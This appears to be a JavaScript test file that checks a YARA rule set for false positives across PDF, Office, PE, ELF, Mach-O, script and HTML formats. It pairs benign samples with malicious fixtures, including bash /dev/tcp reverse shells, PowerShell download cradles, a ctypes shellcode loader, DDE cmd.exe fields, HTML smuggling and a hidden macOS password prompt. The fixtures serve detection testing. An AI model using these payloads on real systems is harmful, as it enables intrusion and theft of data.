'use strict';
// yara-rules-precision.test.js — bundled rules that used to fire on benign
// files: each case pins one true positive and the benign shape that must
// stay quiet.

const { test } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const { loadModules } = require('../helpers/load-bundle.js');

const { YaraEngine } = loadModules(['src/constants.js', 'src/yara-engine.js'], { expose: ['YaraEngine'] });
const RULES_DIR = path.join(__dirname, '..', '..', 'src', 'rules');
const source = fs.readdirSync(RULES_DIR).sort().map(f => fs.readFileSync(path.join(RULES_DIR, f), 'utf8')).join('\n');
const parsed = YaraEngine.parseRules(source);
const rules = parsed.rules || parsed;

function fired(bytes, formatTag) {
  const buf = typeof bytes === 'string' ? Uint8Array.from(Buffer.from(bytes, 'latin1')) : bytes;
  return new Set(Array.from(YaraEngine.scan(buf, rules, { context: { formatTag } }), r => r.ruleName));
}
const utf8 = s => Uint8Array.from(Buffer.from(s, 'utf8'));
const utf16 = s => Uint8Array.from(Buffer.from(s, 'utf16le'));

test('Right_To_Left_Override: RLO before an executable extension', () => {
  assert.ok(fired(utf8('attachment: invoice\u202Efdp.exe\n'), 'plaintext').has('Right_To_Left_Override'));
  assert.ok(fired(utf16('invoice\u202Egnp.scr'), 'lnk').has('Right_To_Left_Override'));
});

test('Right_To_Left_Override: stray U+202E bytes are not spoofing', () => {
  // Binary data contains E2 80 AE by chance; RTL text uses it legitimately.
  assert.ok(!fired(Uint8Array.of(0x89, 0x50, 0x4E, 0x47, 0xE2, 0x80, 0xAE, 0x00, 0x13), 'image').has('Right_To_Left_Override'));
  assert.ok(!fired(utf8('\u202Eשלום world\u202C and a readme.txt'), 'plaintext').has('Right_To_Left_Override'));
});

test('PDF_AutoOpen_Action: needs an active action, not just an initial view', () => {
  const view = '%PDF-1.7\n1 0 obj << /Type /Catalog /OpenAction [3 0 R /Fit] >> endobj\n';
  assert.ok(!fired(view, 'pdf').has('PDF_AutoOpen_Action'));
  const js = '%PDF-1.7\n1 0 obj << /Type /Catalog /OpenAction 5 0 R >> endobj\n5 0 obj << /S /JavaScript /JS (app.alert(1)) >> endobj\n';
  assert.ok(fired(js, 'pdf').has('PDF_AutoOpen_Action'));
  const launch = '%PDF-1.4\n1 0 obj << /AA << /O 6 0 R >> >> endobj\n6 0 obj << /S /Launch /F (cmd.exe) >> endobj\n';
  assert.ok(fired(launch, 'pdf').has('PDF_AutoOpen_Action'));
});

test('PDF_Launch_Program: a Launch that runs a program, not one that opens a document', () => {
  const cmd = '%PDF-1.4\n5 0 obj << /S /Launch /Win << /F (cmd.exe) /P (/c calc) >> >> endobj\n';
  assert.ok(fired(cmd, 'pdf').has('PDF_Launch_Program'));
  const after = '%PDF-1.4\n5 0 obj << /F (C:\\\\Users\\\\Public\\\\run.bat) /S /Launch >> endobj\n';
  assert.ok(fired(after, 'pdf').has('PDF_Launch_Program'));
  const doc = '%PDF-1.4\n5 0 obj << /S /Launch /F (appendix.pdf) >> endobj\n';
  assert.ok(!fired(doc, 'pdf').has('PDF_Launch_Program'));
  assert.ok(fired(doc, 'pdf').has('PDF_Launch_Action'));
});

test('PDF_GoToR_Remote_Link: a remote or UNC target, not a sibling file or a GoToE', () => {
  assert.ok(fired('%PDF-1.4\n<< /S /GoToR /F (\\\\\\\\host\\\\share\\\\a.pdf) /D [0 /Fit] >>', 'pdf').has('PDF_GoToR_Remote_Link'));
  assert.ok(fired('%PDF-1.4\n<< /S /GoToR /F << /FS /URL /F (https://x.example/a.pdf) >> >>', 'pdf').has('PDF_GoToR_Remote_Link'));
  assert.ok(!fired('%PDF-1.4\n<< /S /GoToR /F (other.pdf) /D [0 /Fit] >>', 'pdf').has('PDF_GoToR_Remote_Link'));
  assert.ok(!fired('%PDF-1.4\n<< /S /GoToE /T << /R /C /N (man.pdf) >> /D [0 /Fit] >>', 'pdf').has('PDF_GoToR_Remote_Link'));
});

test('PDF_Obfuscated_Stream: a chain of three filters or a repeated one, not ASCII85 over LZW', () => {
  assert.ok(fired('%PDF-1.4\n<< /Filter [/ASCIIHexDecode /ASCII85Decode /FlateDecode] >>', 'pdf').has('PDF_Obfuscated_Stream'));
  assert.ok(fired('%PDF-1.4\n<< /Filter [/FlateDecode /FlateDecode] >>', 'pdf').has('PDF_Obfuscated_Stream'));
  assert.ok(!fired('%PDF-1.2\n<< /Filter [/ASCII85Decode /LZWDecode] >> << /Filter /ASCIIHexDecode >> << /Filter /RunLengthDecode >>', 'pdf').has('PDF_Obfuscated_Stream'));
});

test('PDF_Eval_Obfuscation: eval called with a decoder, not the words', () => {
  assert.ok(fired('%PDF-1.4\n<< /S /JavaScript /JS (eval\\(unescape\\(x\\)\\)) >>', 'pdf').has('PDF_Eval_Obfuscation'));
  assert.ok(!fired('%PDF-1.4\n<< /S /JavaScript /JS (app.alert\\("evaluation: atob and unescape are not used"\\)) >>', 'pdf').has('PDF_Eval_Obfuscation'));
});

test('Space_Delimited_Hex_Payload: hex bytes, not a run of decimal numbers', () => {
  const decimal = Array.from({ length: 60 }, (_, i) => String(10 + (i * 7) % 89)).join(' ');
  assert.ok(!fired('%PDF-1.4\n[' + decimal + ']\n', 'pdf').has('Space_Delimited_Hex_Payload'));
  const hex = Array.from({ length: 60 }, (_, i) => ((i * 37) & 255).toString(16).padStart(2, '0')).join(' ');
  assert.ok(fired('payload = "' + hex + '"\n', 'plaintext').has('Space_Delimited_Hex_Payload'));
});

test('PostEx_Tool_Reference: PowerView the tool, not Powerview the town', () => {
  assert.ok(fired('Import-Module .\\PowerView.ps1; Get-NetUser\n', 'plaintext').has('PostEx_Tool_Reference'));
  assert.ok(!fired('<City lic="5266">Powerview</City>\n', 'plaintext').has('PostEx_Tool_Reference'));
  // Its script, however it is spelt.
  assert.ok(fired('IEX (New-Object Net.WebClient).DownloadString("http://10.0.0.5/powerview.ps1")\n', 'plaintext').has('PostEx_Tool_Reference'));
});

// Minimal ELF: magic, e_type at offset 16 (1 = relocatable / .ko, 2 = exec,
// 3 = shared), then whatever strings the case needs.
function elf(type, ...strings) {
  const head = new Uint8Array(64);
  head.set([0x7F, 0x45, 0x4C, 0x46, 2, 1, 1]);
  head[16] = type;
  return Uint8Array.from([...head, ...Buffer.from('\0' + strings.join('\0') + '\0', 'latin1')]);
}

test('Embedded_PE_Header: needs a real PE header, not just MZ', () => {
  const img = new Uint8Array(1024);
  img.set([0x89, 0x50, 0x4E, 0x47]);
  img.set([0x4D, 0x5A], 200);                       // stray MZ
  assert.ok(!fired(img, 'image').has('Embedded_PE_Header'));
  img.set([0x4D, 0x5A], 400); img[400 + 0x3C] = 0x80; img.set([0x50, 0x45, 0, 0], 400 + 0x80);
  assert.ok(fired(img, 'image').has('Embedded_PE_Header'));
  assert.ok(!fired(img, 'zip').has('Embedded_PE_Header'), 'archives hold executables legitimately');
  assert.ok(!fired(img, 'elf').has('Embedded_PE_Header'), 'EFI stubs inside ELF tools');
});

test('ELF_Reverse_Shell: a target, not a bare /dev/tcp feature', () => {
  assert.ok(fired(elf(2, 'bash -i >& /dev/tcp/10.0.0.5/4444 0>&1'), 'elf').has('ELF_Reverse_Shell'));
  assert.ok(fired(elf(2, 'socket', 'connect', 'dup2', 'execve', '/bin/sh'), 'elf').has('ELF_Reverse_Shell'));
  // bash itself: implements /dev/tcp, links the same calls, and is big.
  const bashLike = Uint8Array.from([...elf(2, '/dev/tcp/', 'socket', 'connect', 'dup2', 'execve', '/bin/sh'), ...new Uint8Array(300 * 1024)]);
  assert.ok(!fired(bashLike, 'elf').has('ELF_Reverse_Shell'));
});

test('ELF_Kernel_Module_Rootkit: only kernel modules touching the syscall table', () => {
  assert.ok(fired(elf(1, '__this_module', 'sys_call_table'), 'elf').has('ELF_Kernel_Module_Rootkit'));
  assert.ok(fired(elf(1, '__this_module', 'kallsyms_lookup_name', 'list_del'), 'elf').has('ELF_Kernel_Module_Rootkit'));
  // kmod / perf: executables that load modules and read kallsyms.
  assert.ok(!fired(elf(3, 'init_module', 'finit_module', 'kallsyms_lookup_name', '__this_module'), 'elf').has('ELF_Kernel_Module_Rootkit'));
});

test('ELF_Container_Escape and ELF_BPF_Rootkit: primitives, not runtime vocabulary', () => {
  assert.ok(fired(elf(2, 'release_agent', 'notify_on_release'), 'elf').has('ELF_Container_Escape'));
  assert.ok(!fired(elf(2, 'docker', 'kubernetes', 'mount', 'chroot', '/proc/sysrq-trigger', 'CAP_SYS_ADMIN'), 'elf').has('ELF_Container_Escape'));
  assert.ok(fired(elf(2, 'bpf_probe_write_user'), 'elf').has('ELF_BPF_Rootkit'));
  assert.ok(!fired(elf(2, 'bpf_probe_read', 'tracepoint', 'kprobe', 'BPF_PROG_LOAD'), 'elf').has('ELF_BPF_Rootkit'));
});

test('PPAM_PPTM_AddIn and Office_Equation_Editor_CLSID', () => {
  const zip = name => Uint8Array.from(Buffer.from('PK\x03\x04' + '\0'.repeat(26) + name, 'latin1'));
  assert.ok(fired(zip('ppt/vbaProject.bin'), 'pptx').has('PPAM_PPTM_AddIn'));
  assert.ok(!fired(zip('word/vbaProject.bin'), 'docx').has('PPAM_PPTM_AddIn'));
  const ole = Uint8Array.from([0xD0, 0xCF, 0x11, 0xE0, ...Buffer.from('Equation.3')]);
  const hits = YaraEngine.scan(ole, rules, { context: { formatTag: 'doc' } }).filter(r => r.ruleName === 'Office_Equation_Editor_CLSID');
  assert.equal(hits.length, 1);
  assert.equal(hits[0].meta.severity, 'medium');
});

test('VBA shell rules: Shell with a variable argument', () => {
  const vba = src => Uint8Array.from(Buffer.from('PK\x03\x04\r\nAttribute VB_Name = "M"\r\n' + src, 'latin1'));
  const hit = fired(vba('Sub AutoOpen()\r\n  cmd = "powershell.exe -nop -w hidden"\r\n  Shell cmd, vbHide\r\nEnd Sub\r\n'), 'docx');
  assert.ok(hit.has('VBA_Shell_Execution'));
  assert.ok(hit.has('VBA_PowerShell_Invocation'));
  // Prose in a comment is not a call.
  assert.ok(!fired(vba("' Shell execution detection demo\r\nSub A()\r\nEnd Sub\r\n"), 'docx').has('VBA_Shell_Execution'));
});

test('JS obfuscation rules: adjacency, not presence', () => {
  const bundle = 'function a(s){return decodeURIComponent(escape(atob(s)))}\nconst f=String.fromCharCode;\nif(x)eval(y);\nnew Function("return this")();\nwindow.location.href=u;document.write(h);\nconst {exec}=require("child_process");exec(cmdLine);\n';
  const hits = fired(bundle, 'js');
  for (const r of ['JS_Obfuscated_Payload', 'JS_Deobfuscation_Heavy', 'JS_Location_Redirect_Obfuscated', 'JS_DocumentWrite_With_Obfuscation', 'NodeJS_Child_Process_Execution']) {
    assert.ok(!hits.has(r), r + ' fired on ordinary library code');
  }
  assert.ok(fired('eval(atob("YWxlcnQoMSk="));', 'js').has('JS_Obfuscated_Payload'));
  assert.ok(fired('Function(unescape("%61"))();\neval(function(p,a,c,k,e,d){return p}("x",1,1,[],0,{}));', 'js').has('JS_Deobfuscation_Heavy'));
  assert.ok(fired('window.location.href = atob("aHR0cHM6Ly9ldmlsLmV4YW1wbGUv");', 'html').has('JS_Location_Redirect_Obfuscated'));
  assert.ok(fired('document.write(unescape("%3Cscript%3E"));', 'html').has('JS_DocumentWrite_With_Obfuscation'));
  assert.ok(fired('const cp = require("child_process");\ncp.exec("powershell -nop -c iwr x")', 'js').has('NodeJS_Child_Process_Execution'));
});

test('SVG / HTML redirect rules need an external destination', () => {
  assert.ok(!fired('<svg xmlns:xlink="http://www.w3.org/1999/xlink"><use xlink:href="#a"/><a href="#b"/></svg>', 'svg').has('SVG_Redirect_Phish'));
  assert.ok(fired('<svg><a href="https://login.evil.example/"><rect/></a></svg>', 'svg').has('SVG_Redirect_Phish'));
  assert.ok(!fired('<html><meta http-equiv="refresh" content="0; url=pip_config.html"></html>', 'html').has('HTML_Meta_Redirect_Phish'));
  assert.ok(fired('<html><meta http-equiv="refresh" content="0; url=https://evil.example/"></html>', 'html').has('HTML_Meta_Redirect_Phish'));
});

test('General_Hex_Encoded_Shellcode needs shellcode markers', () => {
  const vec = '"' + '\\x00\\x01\\x02\\x03\\x04\\x05\\x06\\x07\\x08\\x09\\x0a\\x0b\\x0c\\x0d\\x0e\\x0f\\x10' + '"';
  assert.ok(!fired(vec, 'py').has('General_Hex_Encoded_Shellcode'));
  const sc = 'buf = b"\\xfc\\xe8\\x82\\x00\\x00\\x00\\x60\\x89\\xe5\\x31\\xc0\\x64\\x8b\\x50\\x30\\x8b\\x52"';
  assert.ok(fired(sc, 'py').has('General_Hex_Encoded_Shellcode'));
});

test('Python_Ctypes_Shellcode_Loader: allocate, copy, run', () => {
  const loader = 'import ctypes\nk=ctypes.windll.kernel32\nm=k.VirtualAlloc(None,n,0x3000,0x40)\nctypes.memmove(m,buf,n)\nk.CreateThread(None,0,m,None,0,None)\n';
  assert.ok(fired(loader, 'py').has('Python_Ctypes_Shellcode_Loader'));
  const linux = 'import ctypes, mmap\nm=mmap.mmap(-1,len(sc),prot=mmap.PROT_READ|mmap.PROT_WRITE|mmap.PROT_EXEC)\nctypes.memmove(addr,sc,len(sc))\nf=ctypes.CFUNCTYPE(None)(addr)\n';
  assert.ok(fired(linux, 'py').has('Python_Ctypes_Shellcode_Loader'));
  // Ordinary ctypes use: a buffer copy, no executable memory.
  assert.ok(!fired('import ctypes\nctypes.memmove(dst, src, n)\nlib = ctypes.CDLL("libc.so.6")\n', 'py').has('Python_Ctypes_Shellcode_Loader'));
});

test('OOXML relationship rules judge each relationship', () => {
  const rels = body => 'PK\x03\x04' + '\0'.repeat(26) + '<?xml version="1.0"?><Relationships>' + body + '</Relationships>';
  const R = (type, target, ext = ' TargetMode="External"') => `<Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/${type}" Target="${target}"${ext}/>`;
  const hits = b => fired(rels(b), 'docx');
  // Template on the author's own disk, ordinary hyperlinks: nothing.
  const benign = hits(R('attachedTemplate', 'file:///C:\\Users\\me\\Templates\\Normal.dotm') + R('hyperlink', 'https://example.com/') + R('oleObject', 'embeddings/oleObject1.bin', ''));
  for (const r of ['Office_Remote_Template_Injection', 'Office_External_OLE_Link', 'Office_External_Relationship']) assert.ok(!benign.has(r), r);
  assert.ok(hits(R('attachedTemplate', 'https://evil.example/t.dotm')).has('Office_Remote_Template_Injection'));
  assert.ok(hits(R('attachedTemplate', '\\\\203.0.113.5\\share\\t.dotm')).has('Office_Remote_Template_Injection'));
  assert.ok(hits(R('frame', 'http://evil.example/f.html')).has('Office_Remote_Template_Injection'));
  assert.ok(hits(R('oleObject', 'http://evil.example/p.rtf')).has('Office_External_OLE_Link'));
  assert.ok(hits(R('image', '\\\\attacker.example\\s\\a.png')).has('Office_External_Relationship'));
  // Attribute order doesn't matter.
  assert.ok(hits('<Relationship Target="https://evil.example/t.dotm" TargetMode="External" Id="r" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate"/>').has('Office_Remote_Template_Injection'));
});

test('OOXML_DDE_Field_Code: DDE or remote include, not every field', () => {
  const doc = x => 'PK\x03\x04' + '\0'.repeat(26) + '<w:document><w:body><w:p><w:r>' + x + '</w:r></w:p></w:body></w:document>';
  assert.ok(fired(doc('<w:instrText xml:space="preserve"> DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc"</w:instrText>'), 'docx').has('OOXML_DDE_Field_Code'));
  assert.ok(fired(doc('<w:instrText> INCLUDEPICTURE "https://evil.example/p.png" \\* MERGEFORMATINET </w:instrText>'), 'docx').has('OOXML_DDE_Field_Code'));
  assert.ok(!fired(doc('<w:instrText> QUOTE "x" </w:instrText><w:instrText> PAGE </w:instrText><w:instrText> INCLUDEPICTURE "media/a.png" </w:instrText>'), 'docx').has('OOXML_DDE_Field_Code'));
});

test('PowerShell rules: the construct on one line, not words anywhere', () => {
  // A long admin module that mentions the pieces separately.
  const module = 'function Install { Invoke-WebRequest -Uri $u -OutFile $f }\n# docs mention Invoke-Expression\n' +
    '$sb = [ScriptBlock]::Create($text)\nStart-Process notepad -WindowStyle Hidden\ncopy a.txt b.txt\n$p = "%TEMP%"\n' +
    'Get-Command Clear-EventLog\n"wmic" -process; call; create\n';
  const hits = fired(module, 'ps1');
  for (const r of ['PowerShell_Download_Cradle', 'PS_ScriptBlock_Reflection_Create', 'PowerShell_Hidden_Window',
    'WMIC_Process_Create', 'Defender_Tampering']) assert.ok(!hits.has(r), r);
  assert.ok(fired('iex (New-Object Net.WebClient).DownloadString("http://x.invalid/a")', 'ps1').has('PowerShell_Download_Cradle'));
  assert.ok(fired('irm https://x.invalid/a.ps1 | iex', 'ps1').has('PowerShell_Download_Cradle'));
  assert.ok(fired('powershell.exe -nop -w hidden -c "Write-Host x"', 'bat').has('PowerShell_Hidden_Window'));
  assert.ok(fired('$m = [System.Management.Automation.ScriptBlock].GetMethod("Create")', 'ps1').has('PS_ScriptBlock_Reflection_Create'));
  assert.ok(fired('wmic /node:10.0.0.5 process call create "cmd /c calc"', 'bat').has('WMIC_Process_Create'));
  assert.ok(fired('Clear-EventLog -LogName Security', 'ps1').has('Defender_Tampering'));
});

test('HTML smuggling, VHD, JSE / VBE, Mirai: the real shapes', () => {
  const smuggle = '<script>var b=atob("UEsDBA==");var u=new Uint8Array(b.length);' +
    'var blob=new Blob([u]);var a=document.createElement("a");a.href=URL.createObjectURL(blob);' +
    'a.download="invoice.zip";a.click();</script>';
  assert.ok(fired(smuggle, 'html').has('HTML_Smuggling'));
  // API documentation mentions the same calls but never triggers a download.
  assert.ok(!fired('<p>new Blob(), URL.createObjectURL(), atob(), Uint8Array</p>', 'html').has('HTML_Smuggling'));

  const vhd = new Uint8Array(1024); vhd.set(Buffer.from('conectix'), 512);
  assert.ok(fired(vhd, 'plaintext').has('VHD_Disk_Image'));
  // A MIME database naming the magic in the middle of a large file.
  assert.ok(!fired('<x/>'.repeat(300) + '<glob pattern="*.vhd"/> conectix vhdxfile' + '<x/>'.repeat(300), 'plaintext').has('VHD_Disk_Image'));

  assert.ok(fired('#@~^XgAAAA==\\ko$K6,JCV^GJqAAAA==^#~@', 'vbs').has('Encoded_Script_File_JSE_VBE'));
  assert.ok(!fired('<mime-type type="text/vbscript.encode"><comment>VBScript.Encode</comment>', 'plaintext').has('Encoded_Script_File_JSE_VBE'));

  const elf = s => Uint8Array.from([0x7F, 0x45, 0x4C, 0x46, ...Buffer.from('\0'.repeat(60) + s, 'latin1')]);
  assert.ok(fired(elf('table_lock_val\0table_unlock_val\0'), 'elf').has('ELF_Mirai_Config'));
  assert.ok(!fired(elf('table_init\0.arc\0.x86\0'), 'elf').has('ELF_Mirai_Config'));
});

// ── Native binaries ─────────────────────────────────────────────────────────
// Strings in an executable are megabytes of unrelated text, so a rule there
// has to name the whole construct. Each case is a benign shape measured on
// real software (Sysinternals, MinGit, /usr/bin, Homebrew bottles).

function pe(...strings) {
  const head = new Uint8Array(256);
  head.set([0x4D, 0x5A]);
  head[0x3C] = 0x80;
  head.set([0x50, 0x45, 0, 0], 0x80);
  head.set(Buffer.from('This program cannot be run in DOS mode'), 0x4E);
  return Uint8Array.from([...head, ...Buffer.from('\0' + strings.join('\0') + '\0', 'latin1')]);
}
function macho(...strings) {
  const head = new Uint8Array(64);
  head.set([0xCF, 0xFA, 0xED, 0xFE]);
  return Uint8Array.from([...head, ...Buffer.from('\0' + strings.join('\0') + '\0', 'latin1')]);
}
const severityOf = (bytes, tag, name) => {
  const buf = typeof bytes === 'string' ? Uint8Array.from(Buffer.from(bytes, 'latin1')) : bytes;
  const hit = YaraEngine.scan(buf, rules, { context: { formatTag: tag } }).find(r => r.ruleName === name);
  return hit ? hit.meta.severity : null;
};

test('PE API rules: the technique, not one of its calls', () => {
  // libcurl: encrypts and lists directories.
  assert.ok(!fired(pe('CryptEncrypt', 'FindFirstFileA', 'FindNextFileA'), 'pe').has('PE_Ransomware_APIs'));
  assert.equal(severityOf(pe('BCryptEncrypt', 'FindFirstFileW', 'FindNextFileW', 'vssadmin delete shadows /all /quiet'), 'pe', 'PE_Ransomware_APIs'), 'critical');

  // Git Credential Manager: reads the user's own stored credentials.
  assert.ok(!fired(pe('CredEnumerateW', 'CredReadW', 'CryptUnprotectData'), 'pe').has('PE_Credential_Theft_APIs'));
  assert.equal(severityOf(pe('LsaRetrievePrivateData'), 'pe', 'PE_Credential_Theft_APIs'), 'medium');

  // Every MSVC binary that looks up its parent process.
  assert.ok(!fired(pe('IsDebuggerPresent', 'NtQueryInformationProcess', 'OutputDebugStringA'), 'pe').has('PE_Anti_Debug_Techniques'));
  assert.ok(fired(pe('CheckRemoteDebuggerPresent', 'NtSetInformationThread', 'NtQueryInformationProcess'), 'pe').has('PE_Anti_Debug_Techniques'));

  assert.ok(!fired(pe('GetProcAddress', 'LoadLibraryA', 'LoadLibraryW'), 'pe').has('PE_Dynamic_API_Resolution'));
  assert.ok(fired(pe('LdrLoadDll', 'LdrGetProcedureAddress'), 'pe').has('PE_Dynamic_API_Resolution'));

  // A debugger reads and writes another process without starting a thread in it.
  assert.ok(!fired(pe('VirtualAllocEx', 'WriteProcessMemory', 'OpenProcess'), 'pe').has('PE_Process_Injection_APIs'));
  assert.ok(fired(pe('VirtualAllocEx', 'WriteProcessMemory', 'CreateRemoteThread'), 'pe').has('PE_Process_Injection_APIs'));

  // Cygwin's fork emulation is the full hollowing sequence: high, not certain.
  assert.equal(severityOf(pe('CreateProcessW', 'NtUnmapViewOfSection', 'WriteProcessMemory', 'ResumeThread'), 'pe', 'PE_Process_Hollowing'), 'high');
  assert.equal(severityOf(pe('RegSetValueExW', 'Software\\Microsoft\\Windows\\CurrentVersion\\Run'), 'pe', 'PE_Registry_Persistence'), 'low');
});

test('PE_Embedded_PE: a second image, not stray MZ bytes', () => {
  const one = pe('MZ', 'PE', 'MZ again');
  assert.ok(!fired(one, 'pe').has('PE_Embedded_PE'));
  const two = Uint8Array.from([...pe('host'), ...pe('payload')]);
  assert.ok(fired(two, 'pe').has('PE_Embedded_PE'));
});

test('ELF rules: section names, files and helpers that mean something', () => {
  // Go binaries: COMPRESS, .protected, refs.packed.
  assert.ok(!fired(elf(2, 'COMPRESSION', 'DECOMPRESS', 'visibility.protected', 'refs.packed-refs'), 'elf').has('ELF_Generic_Packer'));
  assert.ok(fired(elf(2, '.text', '.packed', '.data'), 'elf').has('ELF_Generic_Packer'));

  // The Go runtime names ptrace and reads /proc/self/status.
  assert.ok(!fired(elf(2, 'ptrace', '/proc/self/status'), 'elf').has('ELF_Ptrace_AntiDebug'));
  // procps prints every field of the status file.
  assert.ok(!fired(elf(2, 'TracerPid', '/proc/self/status', 'VmRSS'), 'elf').has('ELF_Ptrace_AntiDebug'));
  assert.ok(fired(elf(2, 'TracerPid', '/proc/self/status'), 'elf').has('ELF_Ptrace_AntiDebug'));

  // busybox: crond, init and a login shell in one binary.
  assert.ok(!fired(elf(2, '/var/spool/cron', 'crontab', '/etc/init.d/', '.profile'), 'elf').has('ELF_Persistence_Mechanism'));
  assert.equal(severityOf(elf(2, '/etc/cron.d', '/etc/systemd/system', '.bashrc'), 'elf', 'ELF_Persistence_Mechanism'), 'medium');

  // bpftrace carries the whole helper table.
  assert.ok(!fired(elf(2, 'bpf_override_return', 'bpf_probe_write_user', 'bpf_skb_vlan_push', 'bpf_l3_csum_replace', 'bpf_clone_redirect'), 'elf').has('ELF_BPF_Rootkit'));

  // /proc/self/exe plus the word "remove" is every program.
  assert.ok(!fired(elf(2, '/proc/self/exe', 'unlink', 'remove'), 'elf').has('ELF_Self_Deletion'));
});

test('Embedded_ZIP_In_Non_Archive: a local file header, not the magic constant', () => {
  const img = new Uint8Array(512);
  img.set([0x89, 0x50, 0x4E, 0x47]);
  // `cmp eax, 0x04034b50` followed by more code.
  img.set([0x50, 0x4B, 0x03, 0x04, 0x0F, 0x85, 0xCB, 0x00, 0x00, 0x00, 0x48, 0x8B], 100);
  assert.ok(!fired(img, 'image').has('Embedded_ZIP_In_Non_Archive'));
  assert.ok(!fired(Uint8Array.from([...elf(2, 'x'), ...img.subarray(100, 140)]), 'elf').has('Embedded_ZIP_In_Non_Archive'));
  // version 20, no flags, deflate, 9-byte name.
  const hdr = new Uint8Array(40);
  hdr.set([0x50, 0x4B, 0x03, 0x04, 20, 0, 0, 0, 8, 0]);
  hdr[26] = 9;
  hdr.set(Buffer.from('a/b/c.txt'), 30);
  img.set(hdr, 300);
  assert.ok(fired(img, 'image').has('Embedded_ZIP_In_Non_Archive'));
  // A ZIP container is members all the way down.
  assert.ok(!fired(Uint8Array.from([...hdr, ...hdr]), 'docx').has('Embedded_ZIP_In_Non_Archive'));
});

test('private keys: a parser names the header, a key has a body', () => {
  const header = '-----BEGIN OPENSSH PRIVATE KEY-----\n';
  const key = header + 'b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW\n';
  // ssh, ssh-keygen, libssh2: the marker constant and nothing after it.
  for (const bin of [elf(2, header), pe(header), macho(header)]) {
    const tag = bin[0] === 0x7F ? 'elf' : bin[0] === 0x4D ? 'pe' : 'macho';
    const hits = fired(bin, tag);
    assert.ok(!hits.has('SSH_Private_Key_Reference'), tag);
    assert.ok(!hits.has('Private_Key_Embedded_In_Binary'), tag);
  }
  assert.ok(fired(elf(2, key), 'elf').has('Private_Key_Embedded_In_Binary'));
  assert.ok(fired(elf(2, '-----BEGIN RSA PRIVATE KEY-----\nProc-Type: 4,ENCRYPTED\nDEK-Info: AES-128-CBC,00\n'), 'elf').has('Private_Key_Embedded_In_Binary'));
  // Text files keep the loose rule: a script that greps for keys is a finding.
  assert.ok(fired('grep -r "-----BEGIN RSA PRIVATE KEY-----" /home', 'bash').has('SSH_Private_Key_Reference'));
  assert.ok(!fired(key, 'plaintext').has('Private_Key_Embedded_In_Binary'));
});

test('generic rules on executables: vault files by path, no script heuristics', () => {
  // fish completions and chezmoi name password managers they integrate with.
  assert.ok(!fired(macho('KeePassXC', 'Dashlane', 'keeper', 'database.kdbx'), 'macho').has('PasswordManager_DB_Reference'));
  assert.ok(fired(macho('%APPDATA%\\Bitwarden\\data.json', 'passwords.kdbx'), 'macho').has('PasswordManager_DB_Reference'));
  assert.ok(fired('copy "%LOCALAPPDATA%\\NordPass" out', 'bat').has('PasswordManager_DB_Reference'));
  // A Go binary: unicode tables next to the words Function( and IEX.
  const go = elf(2, '\\u0041'.repeat(20), 'Function(', 'IEX');
  assert.ok(!fired(go, 'elf').has('Unicode_Escape_Obfuscation'));
  assert.ok(fired('var s = "' + '\\u0041'.repeat(20) + '"; eval(s);', 'js').has('Unicode_Escape_Obfuscation'));
});

test('Mach-O rules: constructs, on Mach-O files only', () => {
  // Every Go program: the syscall package imports all of these.
  const goish = macho('_socket', '_connect', '_dup2', '_execve', '_accept', '_listen', '/bin/sh');
  assert.ok(!fired(goish, 'macho').has('MachO_Reverse_Shell'));
  const shell = macho('_socket', '_connect', '_dup2', '_execve', '/bin/sh');
  assert.equal(severityOf(shell, 'macho', 'MachO_Reverse_Shell'), 'high');
  // The same imports in a multi-megabyte program are unrelated features.
  assert.ok(!fired(Uint8Array.from([...shell, ...new Uint8Array(300 * 1024)]), 'macho').has('MachO_Reverse_Shell'));
  assert.ok(fired(macho('bash -i >& /dev/tcp/203.0.113.7/4444 0>&1'), 'macho').has('MachO_Reverse_Shell'));

  // A base58-looking run of letters is not a wallet, and not a miner.
  assert.ok(!fired(macho('1BvBMSEYstWetqTFn5Au4m4GFg7xJaNVN2', 'hashrate'), 'macho').has('MachO_Cryptominer'));
  assert.ok(fired(macho('stratum+tcp://pool.example:3333', 'xmrig'), 'macho').has('MachO_Cryptominer'));

  // aws-vault: Keychain API, the login keychain, and the words Chrome / Cookies.
  assert.ok(!fired(macho('SecItemCopyMatching', 'login.keychain', 'Chrome', 'Cookies'), 'macho').has('MachO_Atomic_Stealer_Keychain'));
  assert.equal(severityOf(macho('login.keychain-db', 'Login Data', 'Cookies.binarycookies', 'key4.db', '/Exodus/'), 'macho', 'MachO_Atomic_Stealer_Keychain'), 'critical');

  // An MFA prompt is a dialog; a stealer hides the answer and tests it.
  const mfa = macho('osascript', 'display dialog "Enter MFA code" default answer ""', 'password');
  assert.ok(!fired(mfa, 'macho').has('MachO_AMOS_Credential_Prompt'));
  assert.ok(!fired(mfa, 'macho').has('MachO_Osascript_Password_Prompt'));
  const amos = macho('osascript', 'display dialog "macOS needs your password" default answer "" with hidden answer', 'dscl . authonly');
  assert.equal(severityOf(amos, 'macho', 'MachO_AMOS_Credential_Prompt'), 'critical');
  assert.equal(severityOf(amos, 'macho', 'MachO_Osascript_Password_Prompt'), 'high');

  // A shell that lists launchctl completions is not installing an agent.
  assert.ok(!fired(macho('~/Library/LaunchAgents', 'KeepAlive', '.plist'), 'macho').has('MachO_Persistence_LaunchAgent'));
  assert.ok(fired(macho('/Library/LaunchAgents/com.x.plist', '<key>RunAtLoad</key>', '<key>ProgramArguments</key>'), 'macho').has('MachO_Persistence_LaunchAgent'));

  assert.equal(severityOf(macho('DYLD_INSERT_LIBRARIES'), 'macho', 'MachO_Dylib_Hijack'), 'low');
  assert.equal(severityOf(macho('AVCaptureSession', 'AVCaptureDeviceInput'), 'macho', 'MachO_Camera_Microphone'), 'low');
  assert.ok(fired(macho('/Library/Application Support/com.apple.TCC/TCC.db'), 'macho').has('MachO_TCC_Database_Access'));
  assert.ok(!fired(macho('_ptrace', '_sysctl', '\x1f\0\0\0'), 'macho').has('MachO_Anti_Debug'));

  // Mach-O rules do not run on other formats.
  assert.ok(!fired(elf(2, 'stratum+tcp://pool.example:3333', 'xmrig', 'DYLD_INSERT_LIBRARIES'), 'elf').has('MachO_Cryptominer'));
});

test('MachO_Encrypted_Binary: cryptid decides', () => {
  const build = cryptid => {
